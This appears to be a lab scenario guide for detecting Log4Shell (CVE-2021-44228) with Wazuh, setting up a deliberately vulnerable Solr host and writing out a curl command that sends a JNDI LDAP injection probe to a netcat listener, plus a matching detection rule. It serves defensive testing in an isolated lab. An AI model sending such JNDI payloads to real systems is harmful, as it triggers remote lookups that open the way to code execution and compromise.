# Scenario 03: Log4Shell (CVE-2021-44228)

**MITRE ATT&CK technique:** T1190 - Exploit Public-Facing Application
**Target:** Vulhub `vulhub/solr:8.11.0` (Apache Solr 8.11.0 with Log4j 2.14.1)
**Difficulty:** intermediate

## Setup

```bash
cd scenarios/03-vulhub-log4shell
vagrant up
ANSIBLE_HOST_KEY_CHECKING=False ansible-playbook -i inventory.ini ../../ansible/wazuh-agent.yml \
  -e wazuh_manager_ip=192.168.56.5
```

Wire Solr's logs into `/var/ossec/etc/ossec.conf` on `log4shell-host`:

```bash
vagrant ssh log4shell-host -c "
sudo sed -i 's|</ossec_config>|  <localfile>\n    <log_format>syslog</log_format>\n    <location>/var/log/solr/solr.log</location>\n  </localfile>\n</ossec_config>|' /var/ossec/etc/ossec.conf
sudo systemctl restart wazuh-agent
"
```

Install [wazuh-rules/log4shell-jndi.xml](../../wazuh-rules/log4shell-jndi.xml) on `wazuh-manager` (`/var/ossec/etc/rules/log4shell-jndi.xml`) and restart `wazuh-manager`.

## Attack walkthrough (from Kali)

1. **Start a local netcat listener** on Kali (`192.168.56.10`) to observe the outbound JNDI LDAP lookup (no external server needed):
   ```bash
   nc -lvnp 1389
   ```
   **Expected output:** `listening on [any] 1389 ...`

2. **Send a Log4Shell JNDI probe** from a second Kali terminal:
   ```bash
   curl -s "http://192.168.56.22:8983/solr/admin/cores?action=\$\{jndi:ldap://192.168.56.10:1389/a\}"
   ```
   **Expected output:** Solr returns JSON (`"status":{}`) while your `nc` listener receives a connection from `192.168.56.22` (the LDAP bind attempt triggered by Log4j).

## What Wazuh should show

- Custom rule **100400** (level `14`, MITRE `T1190`) in [wazuh-rules/log4shell-jndi.xml](../../wazuh-rules/log4shell-jndi.xml) matches `${jndi:` / `jndi:ldap` in `/var/log/solr/solr.log`.
- Check **Threat Hunting / Security Events** at `https://192.168.56.5:443` filtered by `rule.id: 100400` or `agent.name: log4shell-target`.

## Cleanup

```bash
vagrant destroy -f
```
